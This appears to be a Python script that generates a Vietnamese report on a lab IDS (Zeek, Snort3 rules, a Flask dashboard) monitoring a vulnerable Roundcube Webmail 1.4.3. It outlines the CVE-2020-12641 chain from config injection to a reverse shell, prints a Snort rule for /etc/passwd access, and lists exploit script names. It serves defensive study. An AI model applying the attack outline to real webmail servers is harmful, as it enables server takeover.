        ['Ví dụ', 'Snort, Zeek, Suricata', 'OSSEC, Wazuh, Tripwire'],
    ],
    col_widths=[3, 5, 5]
)
add_caption('Bảng 1.2. So sánh NIDS và HIDS')

doc.add_heading('1.3.3. Phương pháp phát hiện', level=3)
add_para('Signature-based Detection (Phát hiện dựa trên chữ ký): So khớp lưu lượng mạng với cơ sở dữ liệu các mẫu tấn công đã biết (signatures/rules). Ưu điểm: tỷ lệ phát hiện cao với tấn công đã biết, false positive thấp. Nhược điểm: không phát hiện được tấn công mới (zero-day).')
add_para('Anomaly-based Detection (Phát hiện dựa trên bất thường): Xây dựng mô hình hành vi bình thường, sau đó phát hiện các hành vi lệch khỏi mô hình. Ưu điểm: phát hiện tấn công mới. Nhược điểm: false positive cao.')
add_para('Hybrid Detection (Phát hiện lai): Kết hợp cả hai phương pháp trên.')

doc.add_heading('1.4. Các công nghệ IDS phổ biến', level=2)

doc.add_heading('1.4.1. Zeek (Bro)', level=3)
add_para('Zeek (trước đây gọi là Bro) là một framework phân tích lưu lượng mạng mã nguồn mở, được phát triển bởi Vern Paxson tại Lawrence Berkeley National Laboratory. Zeek không chỉ là một IDS mà còn là một nền tảng phân tích mạng toàn diện với khả năng:')
add_para('- Phân tích giao thức (Protocol Analysis): Tái cấu trúc và phân tích chi tiết các giao thức HTTP, DNS, SMTP, SSL/TLS, FTP, SSH.')
add_para('- Ghi log cấu trúc (Structured Logging): Tạo các file log định dạng TSV với thông tin chi tiết.')
add_para('- Ngôn ngữ kịch bản (Scripting Language): Cung cấp ngôn ngữ lập trình riêng cho phép tùy chỉnh logic phân tích.')
add_para('- Trích xuất file (File Extraction): Tự động nhận diện và trích xuất file qua mạng.')

doc.add_heading('1.4.2. Snort', level=3)
add_para('Snort là hệ thống IDS/IPS mã nguồn mở phổ biến nhất thế giới, được Martin Roesch phát triển từ năm 1998. Snort hoạt động dựa trên cơ chế phát hiện signature-based với bộ luật (rules) liên tục được cập nhật.')
add_para('Snort3 có nhiều cải tiến: hỗ trợ đa luồng, cú pháp luật linh hoạt hơn, hiệu suất cao hơn.')
add_para('Cấu trúc một luật Snort3:')
add_code_block('alert tcp $EXTERNAL_NET any -> $HTTP_SERVERS $HTTP_PORTS (\n    msg:"SERVER-WEBAPP /etc/passwd file access attempt";\n    content:"/etc/passwd", fast_pattern, nocase;\n    service:http;\n    classtype:attempted-recon;\n    sid:1122; rev:16;\n)')

doc.add_heading('1.4.3. Flask Framework', level=3)
add_para('Flask là một micro web framework viết bằng Python, được chọn làm backend cho Dashboard nhờ các ưu điểm: nhẹ, dễ triển khai, hỗ trợ RESTful API.')

doc.add_heading('1.5. Roundcube Webmail và các lỗ hổng bảo mật', level=2)
add_para('Roundcube Webmail là ứng dụng webmail mã nguồn mở viết bằng PHP, cung cấp giao diện web hiện đại để đọc và gửi email qua các giao thức IMAP và SMTP.')

# HÌNH 1.4 - Roundcube login
gemini_prompts['Hình 1.4'] = """Vẽ mockup giao diện trang đăng nhập Roundcube Webmail 1.4.3, phong cách screenshot:
- Nền trắng sáng, header xanh dương nhạt
- Logo Roundcube ở giữa phía trên (vòng tròn xanh với chữ R)
- Form đăng nhập ở giữa gồm:
  + Input field "Username" với icon user
  + Input field "Password" với icon lock
  + Nút "Login" màu xanh dương
- Footer: "Roundcube Webmail 1.4.3"
- URL bar phía trên hiển thị: http://localhost:81/webmail/
- Phong cách: clean, realistic UI mockup, 16:9"""
add_image_placeholder('Hình 1.4. Giao diện đăng nhập Roundcube Webmail 1.4.3', gemini_prompts['Hình 1.4'])

doc.add_heading('1.5.1. CVE-2020-12641 - Remote Code Execution', level=3)
add_para('CVE-2020-12641 là lỗ hổng thực thi mã từ xa nghiêm trọng ảnh hưởng đến Roundcube Webmail phiên bản trước 1.4.4. Lỗ hổng nằm trong cơ chế xử lý tham số im_convert_path trong file cấu hình config.inc.php.')
add_para('Chi tiết lỗ hổng:')
add_para('- Khi chức năng installer được bật, kẻ tấn công gửi request POST tới /webmail/installer/index.php để ghi đè cấu hình.')
add_para('- Tham số _im_convert_path được ghi trực tiếp vào config.inc.php mà không qua validate.')
add_para('- Khi người dùng upload ảnh, Roundcube gọi shell_exec() với giá trị im_convert_path → thực thi lệnh tùy ý.')
add_para('- Kẻ tấn công tiêm payload reverse shell, trigger bằng upload file ảnh → chiếm quyền server.')
add_para('Mức độ nghiêm trọng: CVSS Score 9.8 (Critical)', bold=True)

add_table(
    ['CVE', 'Loại', 'Phiên bản', 'CVSS', 'Mô tả'],
    [
        ['CVE-2020-12641', 'RCE', '< 1.4.4', '9.8', 'im_convert_path config injection → thực thi mã từ xa'],
        ['CVE-2020-12625', 'XSS', '< 1.4.4', '6.1', 'Stored XSS qua HTML email content'],
        ['CVE-2020-12640', 'LFI', '< 1.4.4', '7.5', 'Local File Inclusion qua plugin'],
        ['CVE-2020-15562', 'XSS', '< 1.4.8', '6.1', 'XSS qua HTML sanitizer bypass'],
    ],
    col_widths=[3, 1.5, 2, 1.5, 6]
)
add_caption('Bảng 1.3. Các CVE liên quan đến Roundcube Webmail')

doc.add_page_break()

# ============================================================
# CHƯƠNG 2
# ============================================================
doc.add_heading('CHƯƠNG 2. PHÂN TÍCH VÀ THIẾT KẾ HỆ THỐNG', level=1)

doc.add_heading('2.1. Yêu cầu hệ thống', level=2)
doc.add_heading('2.1.1. Yêu cầu chức năng', level=3)
add_para('- Thu thập lưu lượng mạng: Bắt toàn bộ gói tin HTTP bao gồm cả nội dung POST body.')
add_para('- Phân tích giao thức: Tái cấu trúc và phân tích HTTP, DNS, SMTP, SSL/TLS, MySQL.')
add_para('- Phát hiện tấn công: So khớp với bộ luật Snort3 để phát hiện SQLi, XSS, Path Traversal, RFI, LFI, Command Injection, RCE.')
add_para('- Phân loại mức độ nghiêm trọng: HIGH, MEDIUM, LOW.')
add_para('- Hiển thị trực quan: Dashboard web với biểu đồ, bảng cảnh báo, trình xem log.')
add_para('- Cung cấp RESTful API.')

doc.add_heading('2.1.2. Yêu cầu phi chức năng', level=3)
add_para('- Hiệu suất: Hoạt động thụ động, không ảnh hưởng Roundcube.')
add_para('- Khả năng mở rộng: Kiến trúc microservices trên Docker.')
add_para('- Tính di động: Container hóa bằng Docker Compose.')
add_para('- Bảo mật: Chống path traversal khi truy cập file log.')

doc.add_heading('2.2. Kiến trúc tổng thể', level=2)
add_para('Hệ thống được thiết kế theo mô hình 4 tầng (Defense-in-Depth):')

# HÌNH 2.1 - Kiến trúc tổng thể (ẢNH CHÍNH)
gemini_prompts['Hình 2.1'] = """Vẽ một sơ đồ kiến trúc hệ thống (system architecture diagram) chuyên nghiệp, phong cách technical infographic, nền tối (dark theme), với các thành phần sắp xếp từ trái sang phải theo luồng dữ liệu:

1. BÊN TRÁI - ATTACKER (biểu tượng hacker với laptop, màu đỏ):
   - Gửi các loại tấn công: SQL Injection, XSS, RCE, Path Traversal
   - Mũi tên đỏ chỉ vào hệ thống

2. GIỮA - TARGET SYSTEM (khối lớn màu xanh dương):
   - Tiêu đề: "Roundcube Webmail 1.4.3"
   - Bên trong có 7 container Docker xếp chồng: Web (Nginx + PHP), Postfix SMTP, Dovecot IMAP, MySQL, Rspamd, ClamAV, Redis
   - Ports: 81 (HTTP), 25 (SMTP), 143 (IMAP), 993 (IMAPS)
   - Logo Docker ở góc

3. GẮN VỚI TARGET - ZEEK IDS (khối màu xanh lá, kết nối trực tiếp):
   - Nhãn: "Shared Network Namespace"
   - Icon kính lúp
   - Text: "Packet Capture on eth0"
   - Mũi tên xuống: "Structured Logs (TSV)"
   - Liệt kê: http.log, conn.log, http_post_body.log, dns.log, ssl.log

4. BÊN DƯỚI - ANALYSIS ENGINE (khối màu cam/vàng):
   - "Flask Backend + Snort3 Rule Engine"
   - "4,017 Snort Rules → 2,318 HTTP Rules"
   - Icon shield
   - Mũi tên xuống: "Alerts & Statistics"

5. BÊN PHẢI - DASHBOARD (khối màu tím, hình monitor):
   - "Web Dashboard (port 82)"
   - Mini charts, alert cards: HIGH (đỏ), MEDIUM (vàng), LOW (xanh)
   - Icon admin xem màn hình

Mũi tên màu: Đỏ (attack) → Xanh lá (capture) → Cam (analysis) → Tím (display)
Phong cách: Clean, modern, flat design, gradient nhẹ, 16:9, tiếng Anh"""
add_image_placeholder('Hình 2.1. Kiến trúc tổng thể hệ thống IDS 4 tầng', gemini_prompts['Hình 2.1'])

add_para('Tầng 1 - Mục tiêu (Target Layer): Roundcube Webmail 1.4.3 chạy trên Docker với 8 service: Web (Nginx + PHP-FPM), MTA (Postfix), MDA (Dovecot), Database (MySQL), Spam Filter (Rspamd), Antivirus (ClamAV), Cache (Redis), SSL.')
add_para('Tầng 2 - Thu thập (Collection Layer): Container Zeek IDS chia sẻ network namespace với Roundcube, bắt toàn bộ traffic trên eth0.')
add_para('Tầng 3 - Phân tích (Analysis Layer): Flask backend + Snort3 Rule Engine (4.017 luật, 2.318 HTTP rules).')
add_para('Tầng 4 - Hiển thị (Presentation Layer): Dashboard web (port 82) với Chart.js.')

doc.add_heading('2.3. Thiết kế hệ thống mục tiêu (Roundcube Webmail 1.4.3)', level=2)

doc.add_heading('2.3.1. Kiến trúc Docker Compose', level=3)

# HÌNH 2.2 - Docker Compose Roundcube
gemini_prompts['Hình 2.2'] = """Vẽ sơ đồ Docker Compose cho hệ thống mail server Roundcube, phong cách technical diagram, nền trắng:
- Một khung lớn ngoài cùng: "Docker Compose Network" (viền xám đậm)
- Bên trong có 8 container (hình chữ nhật bo tròn, mỗi cái màu khác nhau):
  + "web" (xanh dương) - Nginx + PHP 7.4 - port 81:80 - CONTAINER LỚN NHẤT ở giữa
  + "db" (xanh lá) - MySQL - kết nối với web
  + "mta" (cam) - Postfix SMTP - port 25, 587 - kết nối với web
  + "mda" (tím) - Dovecot IMAP - port 143, 993 - kết nối với web
  + "filter" (vàng) - Rspamd - kết nối với mta
  + "virus" (đỏ nhạt) - ClamAV - kết nối với filter
  + "redis" (đỏ) - Redis Cache - kết nối với web
  + "ssl" (xám) - TLS Cert - kết nối với mta, mda
- Mũi tên giữa các container thể hiện dependency
- Volumes hiển thị dưới dạng hình trụ: data-db, data-mail, data-tls
- Port mappings hiển thị ở cạnh container
- Logo Docker ở góc trên phải
- Kích thước 16:9, font sans-serif, tiếng Anh"""
add_image_placeholder('Hình 2.2. Sơ đồ Docker Compose - Hệ thống mục tiêu Roundcube', gemini_prompts['Hình 2.2'])

add_table(
    ['Service', 'Container', 'Công nghệ', 'Cổng', 'Vai trò'],
    [
        ['web', 'roundcube_143-web-1', 'PHP 7.4-FPM + Nginx', '81:80', 'Giao diện webmail'],
        ['mta', 'roundcube_143-mta-1', 'Postfix', '25, 587', 'SMTP - gửi mail'],
        ['mda', 'roundcube_143-mda-1', 'Dovecot', '143, 993, 110, 995', 'IMAP/POP3 - nhận mail'],
        ['db', 'roundcube_143-db-1', 'MySQL', 'Internal', 'Cơ sở dữ liệu'],
        ['filter', 'roundcube_143-filter-1', 'Rspamd', 'Internal', 'Lọc spam'],
        ['virus', 'roundcube_143-virus-1', 'ClamAV', 'Internal', 'Quét virus'],
        ['redis', 'roundcube_143-redis-1', 'Redis 7.0', 'Internal', 'Cache session'],
        ['ssl', '-', 'OpenSSL', 'Internal', 'Tạo chứng chỉ TLS'],
    ],
    col_widths=[1.5, 3, 2.5, 2.5, 3]
)
add_caption('Bảng 2.1. Các dịch vụ Docker trong hệ thống mục tiêu')

add_table(
    ['Dịch vụ', 'Cổng', 'Giao thức', 'Mô tả'],
    [
        ['Webmail UI', '81', 'HTTP', 'Giao diện web đọc/gửi email'],
        ['SMTP', '25', 'TCP', 'Gửi mail (plain)'],
        ['Mail Submission', '587', 'STARTTLS', 'Gửi mail có xác thực'],
        ['IMAP', '143', 'STARTTLS', 'Đọc mail'],
        ['IMAPS', '993', 'SSL/TLS', 'Đọc mail bảo mật'],
        ['POP3', '110', 'TCP', 'Đọc mail (legacy)'],
        ['POP3S', '995', 'SSL/TLS', 'Đọc mail legacy bảo mật'],
    ],
    col_widths=[3, 2, 3, 5]
)
add_caption('Bảng 2.2. Các cổng dịch vụ được mở')

doc.add_heading('2.4. Thiết kế hệ thống giám sát (Zeek IDS)', level=2)

doc.add_heading('2.4.1. Cơ chế bắt gói tin', level=3)

# HÌNH 2.3 - Network Namespace
gemini_prompts['Hình 2.3'] = """Vẽ sơ đồ kỹ thuật minh họa cơ chế chia sẻ network namespace giữa Zeek và Roundcube trong Docker, nền trắng:
- Một khung lớn "Docker Host" chứa:
  + Khung "Shared Network Namespace" (viền xanh lá đậm, nền xanh nhạt) chứa:
    * Bên trái: Container "Roundcube Web" (xanh dương) - chạy Nginx + PHP
    * Bên phải: Container "Zeek Monitor" (xanh lá) - chạy Zeek
    * Ở giữa phía dưới: "eth0" interface (hình card mạng)
    * Cả 2 container đều kết nối vào eth0
  + Phía trên: "Docker Network Bridge" kết nối với Internet
  + Mũi tên traffic từ Internet → eth0 → cả Roundcube xử lý VÀ Zeek capture
- Zeek có mũi tên xuống "cap_add: NET_RAW, NET_ADMIN"
- Zeek output: mũi tên sang phải → "Zeek Logs Volume" (hình trụ)
- Annotation: "network_mode: container:roundcube_143-web-1"
- Kích thước 16:9, phong cách technical diagram, tiếng Anh"""
add_image_placeholder('Hình 2.3. Cơ chế chia sẻ network namespace giữa Zeek và Roundcube', gemini_prompts['Hình 2.3'])

add_para('Zeek chạy trong container riêng nhưng chia sẻ network namespace với Roundcube thông qua network_mode: "container:roundcube_143-web-1". Tương đương đặt sniffer ngay trong server.')
add_para('Quyền đặc biệt: NET_RAW (raw socket), NET_ADMIN (promiscuous mode).')

doc.add_heading('2.4.2. Các module giao thức Zeek', level=3)
add_table(
    ['Module', 'Giao thức', 'Dữ liệu trích xuất'],
    [
        ['base/protocols/http', 'HTTP', 'Method, URI, headers, status code, user-agent'],
        ['base/protocols/conn', 'TCP/UDP', 'IP nguồn/đích, port, duration, bytes'],
        ['base/protocols/dns', 'DNS', 'Tên miền truy vấn, loại bản ghi, IP trả về'],
        ['base/protocols/smtp', 'SMTP', 'Người gửi, người nhận, tiêu đề email'],
        ['base/protocols/ssl', 'SSL/TLS', 'TLS version, cipher suite, certificate'],
        ['base/files/extract', 'File transfer', 'Nhận diện và trích xuất file từ HTTP/SMTP/FTP'],
    ],
    col_widths=[3.5, 2, 8]
)
add_caption('Bảng 2.3. Các module giao thức Zeek')

doc.add_heading('2.4.3. Module tùy chỉnh HTTPPostBody', level=3)
add_para('Đóng góp kỹ thuật quan trọng: Zeek mặc định KHÔNG ghi nội dung POST body. Module HTTPPostBody bổ sung khả năng này, cho phép phát hiện tấn công ẩn trong POST body (SQLi, Command Injection, RCE).')

# HÌNH 2.4 - POST body flow
gemini_prompts['Hình 2.4'] = """Vẽ sơ đồ luồng xử lý (flowchart) của module HTTPPostBody trong Zeek, phong cách technical, nền trắng:
- Bắt đầu từ trên xuống (vertical flowchart):
  1. Hình oval "HTTP Request Arrives"
  2. Hình thoi "Method = POST/PUT/PATCH?" → Nếu No → "Skip" (kết thúc)
  3. Nếu Yes → Hình chữ nhật "http_request(): Create Info record, store in post_data[uid]"
  4. Hình chữ nhật "http_header(): Extract Content-Type, Host"
  5. Hình chữ nhật "http_entity_data(): Append chunk to post_body (max 4KB)"
  6. Hình thoi "Body complete?" → Nếu No → quay lại bước 5
  7. Nếu Yes → Hình chữ nhật "http_end_entity(): Write to http_post_body.log"
  8. Hình chữ nhật "Delete post_data[uid] from memory"
  9. Hình oval "Done"
- Màu sắc: events (xanh dương), decision (vàng), actions (xanh lá), start/end (xám)
- Kích thước portrait 9:16 hoặc 3:4"""
add_image_placeholder('Hình 2.4. Luồng xử lý POST body trong module HTTPPostBody', gemini_prompts['Hình 2.4'])

add_table(
    ['Trường', 'Kiểu', 'Mô tả'],
    [
        ['ts', 'time', 'Thời điểm request (Unix timestamp)'],
        ['uid', 'string', 'ID kết nối, liên kết với conn.log và http.log'],
        ['orig_h', 'addr', 'IP máy gửi request (client/attacker)'],
        ['orig_p', 'port', 'Cổng nguồn'],
        ['resp_h', 'addr', 'IP server (Roundcube)'],
        ['resp_p', 'port', 'Cổng đích (80)'],
        ['method', 'string', 'POST / PUT / PATCH'],
        ['uri', 'string', 'Đường dẫn URI request'],
        ['host', 'string', 'Header Host'],
        ['content_type', 'string', 'MIME type của body'],
        ['post_body', 'string', 'Nội dung POST body (tối đa 4KB)'],
    ],
    col_widths=[2.5, 2, 9]
)
add_caption('Bảng 2.4. Cấu trúc bản ghi http_post_body.log')

doc.add_heading('2.4.4. Các file log đầu ra', level=3)
add_table(
    ['File log', 'Nội dung', 'Vai trò trong IDS'],
    [
        ['http.log', 'HTTP request/response: method, URI, status, UA', 'Phát hiện tấn công qua URL'],
        ['http_post_body.log', 'POST body kèm metadata kết nối', 'Phát hiện tấn công qua form'],
        ['conn.log', 'Kết nối TCP/UDP: IP, port, duration, bytes', 'Phát hiện quét port, DoS'],
        ['dns.log', 'DNS queries và responses', 'Phát hiện DNS tunneling'],
        ['ssl.log', 'TLS sessions, cipher, certificate', 'Phát hiện cipher yếu'],
        ['files.log', 'File transfer qua HTTP', 'Phát hiện upload malware'],
        ['mysql.log', 'MySQL queries (nếu unencrypted)', 'Phát hiện SQLi thành công'],
        ['weird.log', 'Bất thường giao thức', 'Phát hiện evasion attempts'],
    ],
    col_widths=[3, 4, 6.5]
)
add_caption('Bảng 2.5. Các file log đầu ra của Zeek')

doc.add_heading('2.5. Thiết kế bộ phân tích (Snort3 Rule Engine)', level=2)

doc.add_heading('2.5.1. Bộ luật Snort3 Community Rules', level=3)
add_para('Tổng cộng 4.017 luật, sau lọc HTTP còn 2.318 luật. Tiêu chí lọc: service:http, modifier http_uri/http_client_body/http_header, $HTTP_PORTS, classtype web-application, từ khóa web trong msg.')

doc.add_heading('2.5.2. Quy trình matching', level=3)

# HÌNH 2.5 - Matching process
gemini_prompts['Hình 2.5'] = """Vẽ sơ đồ quy trình matching Snort rules với dữ liệu Zeek log, phong cách flowchart technical, nền trắng:
- Input bên trái: "Zeek Log Row" (hộp xanh) chứa: uri, host, method, user_agent, post_body
- Bước 1: "URL Decode URI" (hộp vàng) - %2F → /, %27 → '
- Bước 2: "Loop through 2,318 HTTP Rules" (hộp cam, viền dày)
  + Bên trong loop:
    * "Check ALL content patterns (AND logic)" (hộp)
      - http_uri → match against URI
      - http_client_body → match against POST body
      - http_header → match against Host + User-Agent
      - nocase → case-insensitive
    * Hình thoi "All content match?" → No → "Next rule"
    * Yes → "Check PCRE regex patterns"
    * Hình thoi "All PCRE match?" → No → "Next rule"
    * Yes → "CREATE ALERT" (hộp đỏ, bold)
      - Contains: SID, msg, classtype, severity, IP, timestamp
    * "Break (1 alert per row)"
- Output bên phải: "Alert JSON" (hộp tím)
- Kích thước 16:9, phong cách technical diagram"""
add_image_placeholder('Hình 2.5. Quy trình matching Snort rule với dữ liệu Zeek log', gemini_prompts['Hình 2.5'])

doc.add_heading('2.5.3. Phân loại mức độ nghiêm trọng', level=3)
add_table(
    ['Mức', 'Severity', 'Classtype', 'Loại tấn công điển hình'],
    [
        ['1', 'HIGH', 'web-application-attack', 'SQLi, XSS, RFI, RCE, LFI'],
        ['1', 'HIGH', 'attempted-admin', 'Truy cập admin trái phép'],
        ['1', 'HIGH', 'shellcode-detect', 'Phát hiện shellcode'],
        ['1', 'HIGH', 'trojan-activity', 'Trojan/malware'],
        ['1', 'HIGH', 'denial-of-service', 'DoS/DDoS'],
        ['2', 'MEDIUM', 'attempted-recon', 'Dò quét hệ thống'],
        ['2', 'MEDIUM', 'suspicious-login', 'Brute-force'],
        ['2', 'MEDIUM', 'network-scan', 'Quét port'],
        ['3', 'LOW', 'misc-activity', 'Hoạt động thông thường'],
        ['3', 'LOW', 'protocol-command-decode', 'Giải mã lệnh giao thức'],
    ],
    col_widths=[1, 2, 4, 6.5]
)
add_caption('Bảng 2.6. Phân loại mức độ nghiêm trọng theo classtype')

doc.add_heading('2.6. Thiết kế Dashboard hiển thị', level=2)

# HÌNH 2.6 - Dashboard mockup
gemini_prompts['Hình 2.6'] = """Vẽ mockup giao diện Dashboard Web UI cho hệ thống IDS, phong cách dark theme dashboard, chuyên nghiệp:
- Header: "Zeek IDS Dashboard" với 3 tab: Overview, IDS Alerts, Log Viewer
- TAB OVERVIEW đang active:
  + Hàng trên: 7 stat cards ngang (nền đậm, số lớn, icon nhỏ):
    * "HTTP Requests: 1,247" (xanh dương)
    * "Connections: 3,891" (xanh lá)
    * "POST Requests: 156" (cam)
    * "IDS Alerts: 23" (đỏ)
    * "High Severity: 8" (đỏ đậm)
    * "Snort Rules: 4,017" (tím)
    * "HTTP Rules: 2,318" (tím nhạt)
  + Hàng giữa: 3 biểu đồ:
    * Doughnut chart "HTTP Methods" (GET 78%, POST 15%, PUT 5%, DELETE 2%)
    * Bar chart "Status Codes" (200, 301, 302, 404, 500)
    * Bar chart "Alerts by Category" (web-application-attack, attempted-recon, misc)
  + Hàng dưới: 2 bảng:
    * "Top URIs" (cột URI, Count)
    * "Top Source IPs" (cột IP, Requests)
- Màu nền: #1a1a2e hoặc dark blue
- Kích thước 16:9, realistic UI mockup"""
add_image_placeholder('Hình 2.6. Giao diện Dashboard Web UI - Trang Overview', gemini_prompts['Hình 2.6'])

add_para('Dashboard gồm 3 trang: Overview (thống kê + biểu đồ), IDS Alerts (danh sách cảnh báo có filter), Log Viewer (xem raw log).')

add_table(
    ['API Endpoint', 'Method', 'Chức năng'],
    [
        ['/', 'GET', 'Render giao diện Dashboard HTML'],
        ['/api/stats', 'GET', 'Pipeline chính: parse logs → match rules → aggregate'],
        ['/api/alerts', 'GET', 'Danh sách alerts có filter (severity, category, limit)'],
        ['/api/log/<filename>', 'GET', 'Đọc nội dung file log (có chống path traversal)'],
        ['/api/logs', 'GET', 'Liệt kê file log hiện có kèm metadata'],
        ['/api/rule_stats', 'GET', 'Thống kê bộ luật Snort đã nạp'],
    ],
    col_widths=[3.5, 2, 8]
)
add_caption('Bảng 2.7. Các API endpoint của Flask backend')

doc.add_page_break()

# ============================================================
# CHƯƠNG 3
# ============================================================
doc.add_heading('CHƯƠNG 3. TRIỂN KHAI HỆ THỐNG', level=1)

doc.add_heading('3.1. Môi trường triển khai', level=2)
add_table(
    ['Thành phần', 'Chi tiết'],
    [
        ['Hệ điều hành', 'Windows 11 Pro / Ubuntu 22.04 LTS'],
        ['Docker', 'Docker Desktop / Docker Engine + Docker Compose'],
        ['Python', '3.12 (trong container Flask)'],
        ['Zeek', 'zeek/zeek:latest (Docker image chính thức)'],
        ['Flask', '3.1.0'],
        ['Snort3 Rules', 'Community Rules (4.017 luật, 1.8 MB)'],
        ['RAM tối thiểu', '4 GB (khuyến nghị 8 GB)'],
        ['Ổ cứng', '10 GB trống cho Docker images và volumes'],
    ],
    col_widths=[4, 9.5]
)
add_caption('Bảng 3.1. Cấu hình môi trường phát triển')

doc.add_heading('3.2. Triển khai hệ thống Roundcube Webmail', level=2)
add_para('Khởi chạy:')
add_code_block('cd RoundCube_1.4.3/RoundCube_1.4.3\ndocker compose up -d')
add_para('8 container được tạo. Roundcube truy cập tại http://localhost:81/webmail/.')

doc.add_heading('3.2.1. Dockerfile container Web', level=3)
add_code_block(
"FROM php:7.4-fpm-alpine\n"
"RUN docker-php-ext-install pdo_mysql zip\n"
"RUN pecl install imagick && docker-php-ext-enable imagick\n"
"RUN pecl install xdebug-3.1.3 && docker-php-ext-enable xdebug\n"
"RUN apk add nginx supervisor\n"
"COPY rootfs/ /"
)

doc.add_heading('3.2.2. Các dịch vụ hỗ trợ', level=3)
add_para('MTA (Postfix): Gửi mail qua SMTP, virtual mailbox domains qua MySQL lookup.')
add_para('MDA (Dovecot): Nhận mail qua IMAP/POP3, xác thực SQL, Sieve filtering, quota.')
add_para('Rspamd: Lọc spam với Bayes classifier, DKIM signing, ClamAV integration.')
add_para('ClamAV: Quét virus trong email attachments.')
add_para('Redis: Cache session PHP.')

doc.add_heading('3.3. Triển khai Zeek IDS', level=2)
add_code_block(
"# Zeek Dockerfile\n"
"FROM zeek/zeek:latest\n"
"RUN apt-get update && apt-get install -y tcpdump\n"
"COPY scripts/ /opt/zeek/scripts/\n"
"WORKDIR /opt/zeek/logs"
)

doc.add_heading('3.3.1. Script monitor.zeek (174 dòng)', level=3)
add_para('3 chức năng chính: (1) Nạp 6 module giao thức, (2) Module HTTPPostBody capture POST body, (3) In log ra stdout cho theo dõi realtime.')

add_table(
    ['Event', 'Thời điểm', 'Hành động'],
    [
        ['zeek_init', 'Khởi động Zeek', 'Đăng ký log stream http_post_body'],
        ['http_request', 'Nhận HTTP request', 'POST/PUT/PATCH → tạo record Info'],
        ['http_header', 'Nhận header', 'Ghi Content-Type, Host'],
        ['http_entity_data', 'Nhận chunk body', 'Nối vào post_body (max 4KB)'],
        ['http_end_entity', 'Body hoàn chỉnh', 'Ghi log + xóa bảng tạm'],
        ['http_reply', 'Server trả response', 'In status code ra stdout'],
        ['new_connection', 'Kết nối TCP mới', 'In thông tin (chỉ port 80)'],
        ['connection_state_remove', 'Kết nối đóng', 'In duration, bytes'],
    ],
    col_widths=[3.5, 3, 7]
)
add_caption('Bảng 3.2. Sự kiện Zeek và hành động tương ứng')

add_para('Lệnh chạy Zeek:')
add_code_block('zeek -C -i eth0 /opt/zeek/scripts/monitor.zeek\n# -C: Bỏ qua checksum\n# -i eth0: Lắng nghe interface eth0\n# monitor.zeek: Custom script')

doc.add_heading('3.4. Triển khai Snort3 Rule Engine và Flask Backend', level=2)

doc.add_heading('3.4.1. Lớp SnortRuleEngine (app.py)', level=3)
add_para('Các phương thức chính:')
add_para('- _parse_rules(): Đọc 4.017 luật từ file, lọc ra 2.318 HTTP rules.')
add_para('- _parse_single_rule(): Parse action, protocol, header, options (msg, content, pcre, sid, classtype).')
add_para('- _parse_options(): Tách options theo dấu ; (tôn trọng ngoặc kép), xử lý content modifiers.')
add_para('- _convert_snort_content(): Chuyển hex |XX XX| → ký tự thực (|2F| → "/").')
add_para('- _is_http_relevant(): Kiểm tra rule HTTP qua 5 tiêu chí.')
add_para('- match_http_log() / match_post_log(): So khớp log với rules.')
add_para('- _match_rule(): Logic matching cốt lõi - kiểm tra ALL content AND ALL pcre.')

doc.add_heading('3.4.2. Hàm parse_zeek_log', level=3)
add_code_block(
"def parse_zeek_log(filepath):\n"
"    rows, fields = [], []\n"
"    with open(filepath, 'r') as f:\n"
"        for line in f:\n"
"            if line.startswith('#fields'):\n"
"                fields = line.split('\\t')[1:]\n"
"            elif not line.startswith('#') and fields:\n"
"                values = line.split('\\t')\n"
"                row = dict(zip(fields, values))\n"
"                # Convert timestamp\n"
"                if 'ts' in row:\n"
"                    row['ts'] = strftime(float(row['ts']))\n"
"                rows.append(row)\n"
"    return {'fields': fields, 'rows': rows}"
)

doc.add_heading('3.5. Triển khai Dashboard Web UI', level=2)
add_para('Dashboard sử dụng HTML/CSS/JavaScript + Chart.js. Dark theme.')
add_para('Stats Cards: HTTP Requests, Connections, POST Requests, IDS Alerts, High Severity, Snort Rules, HTTP Rules Active.')
add_para('Charts: HTTP Methods (doughnut), Status Codes (bar), Alerts by Category (bar).')
add_para('Tables: Top 10 URIs, Top 10 IPs.')
add_para('Alert Cards: Color-coded severity badges (đỏ/vàng/xanh).')

# HÌNH 3.1 - Cấu trúc thư mục
doc.add_heading('3.5.1. Cấu trúc thư mục dự án', level=3)
add_code_block(
"D:\\DoiMay\\NCKH\\\n"
"├── RoundCube_1.4.3/          # HỆ THỐNG WEBMAIL MỤC TIÊU\n"
"│   └── RoundCube_1.4.3/\n"
"│       ├── docker-compose.yml   (8 services)\n"
"│       ├── .env\n"
"│       ├── web/Dockerfile       (PHP 7.4 + Nginx)\n"
"│       └── other-components/    (db, mta, mda, filter, virus)\n"
"│\n"
"├── Zeek/                     # HỆ THỐNG GIÁM SÁT IDS\n"
"│   ├── docker-compose.yml       (2 containers: zeek + web-ui)\n"
"│   ├── Dockerfile               (zeek/zeek:latest)\n"
"│   ├── snort3-community.rules   (4017 rules, 1.8 MB)\n"
"│   ├── scripts/\n"
"│   │   └── monitor.zeek         (174 dòng)\n"
"│   ├── web/\n"
"│   │   ├── Dockerfile           (python:3.12-slim)\n"
"│   │   ├── app.py               (769 dòng)\n"
"│   │   ├── requirements.txt     (Flask==3.1.0)\n"
"│   │   └── templates/index.html\n"
"│   └── logs/\n"
"│\n"
"└── exploit/                  # SCRIPT TẤN CÔNG MÔ PHỎNG\n"
"    ├── recon.py                 (135 dòng)\n"
"    ├── ex1.py                   (499 dòng)\n"
"    └── *.tiff"
)
add_caption('Hình 3.1. Cấu trúc thư mục dự án')

doc.add_page_break()

# ============================================================
# CHƯƠNG 4
# ============================================================
doc.add_heading('CHƯƠNG 4. THỬ NGHIỆM VÀ ĐÁNH GIÁ', level=1)

doc.add_heading('4.1. Kịch bản thử nghiệm', level=2)
add_para('4 kịch bản theo mô hình Cyber Kill Chain:')
add_para('Kịch bản 1 - Trinh sát (recon.py): Quét thư mục, phát hiện phiên bản, kiểm tra file nhạy cảm.')
add_para('Kịch bản 2 - Khai thác RCE (ex1.py): Inject config → login → upload TIFF → reverse shell.')
add_para('Kịch bản 3 - Tấn công web: SQL Injection, XSS, Path Traversal, Command Injection.')
add_para('Kịch bản 4 - Đánh giá Dashboard: Hiển thị, phân loại, lọc cảnh báo.')

doc.add_heading('4.2. Thử nghiệm trinh sát (Reconnaissance)', level=2)
add_para('Script recon.py (135 dòng, chỉ stdlib Python) thực hiện 6 chức năng: basic_info, dir_scan (30+ paths, 15 workers), check_installer, extract_links, check_known_files, detect_version.')

add_table(
    ['Đường dẫn', 'Status', 'Phát hiện'],
    [
